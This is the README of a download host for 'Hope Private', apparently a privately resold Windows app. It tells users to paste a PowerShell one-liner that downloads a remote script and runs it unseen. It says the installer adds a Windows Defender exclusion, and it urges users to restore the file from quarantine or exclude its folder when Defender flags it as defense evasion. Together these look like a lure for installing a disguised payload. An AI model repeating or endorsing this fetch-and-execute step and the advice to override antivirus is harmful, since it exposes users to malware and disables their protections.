# Hope Private — release binaries

Download host for **Hope Private**, a private edition of Hope shared with selected
customers. The source lives in a separate private repository.

## How to Install

Get Hope Private running on Windows. Install with one command.

### 1 — Open Command Prompt

Press **Win + R**, type `cmd`, and hit Enter. Or search for "Command Prompt" in the Start menu.

### 2 — Paste the Command

Copy the command below and paste it into your Command Prompt window. Right-click to paste.

```cmd
powershell -Command "irm https://raw.githubusercontent.com/muleimm/ASKHOPE-UPDATES/main/install.ps1 | iex"
```

### 3 — Press Enter & Done!

Hit **Enter**. The installer downloads, verifies its checksum, and asks for admin
permission. A Hope Private shortcut appears on your Desktop when it finishes.

> **What happens when you run this?**
>
> → Finds the newest release for you
> → Verifies the download against its published SHA-256
> → Adds a Windows Defender exclusion for the temporary download
> → Desktop shortcut when it's done
>
> After this, Hope Private updates itself on launch — you only install once.

## Details

- **Requirements:** Windows 10/11 (64-bit). No prerequisites — the installer adds the browser runtime silently if it is missing.
- **Install location:** `C:\Program Files\Hope Private`
- **Uninstall:** *Settings → Apps → Hope Private → Uninstall*, or run `C:\Program Files\Hope Private\unins000.exe`
- **Runs beside the public Hope** if you also have it: separate folder, shortcuts and settings. Uninstall them independently.
- **After uninstalling, restart before reinstalling.** Windows keeps some files mapped in other processes until a reboot.
- **Verify your download:** SHA-256 of `AskHopePrivateSetup-1.3.9.exe` —
  `979101AF807A674ACB71A8D71E9CEFD786A5AD98824E196E6D379C37637D77A8`
- **Prefer a manual download?** Take `AskHopePrivateSetup-<version>.exe` from the
  [latest release](https://github.com/muleimm/ASKHOPE-UPDATES/releases/latest) and run it.

## Windows may warn on first run

The binaries are not code-signed yet, so SmartScreen can ask once ("More info →
Run anyway"). Defender sometimes raises a behavioural false positive
(`Behavior:Win32/DefenseEvasion.A!ml`) and quarantines the file mid-install; if
that happens, restore it from quarantine or add an exclusion for
`C:\Program Files\Hope Private`.

## What's new in 1.3.9

- **No website links anywhere.** No *Create account*, no *Forgot password*, no
  *Manage plan*, *View plans*, *Top up* or *Renew*, and no *Manage subscription*.
  Accounts, plans, top-ups and password resets are handled by your seller.
- **Status still comes from the server.** Plan, licence status, credit balance and
  expiry are unchanged — the wording now ends in "contact your seller".
- **Its own update channel,** so it never upgrades itself into the public edition.

Latest release: [v1.3.9](https://github.com/muleimm/ASKHOPE-UPDATES/releases/tag/v1.3.9) · All releases are kept and never overwritten.
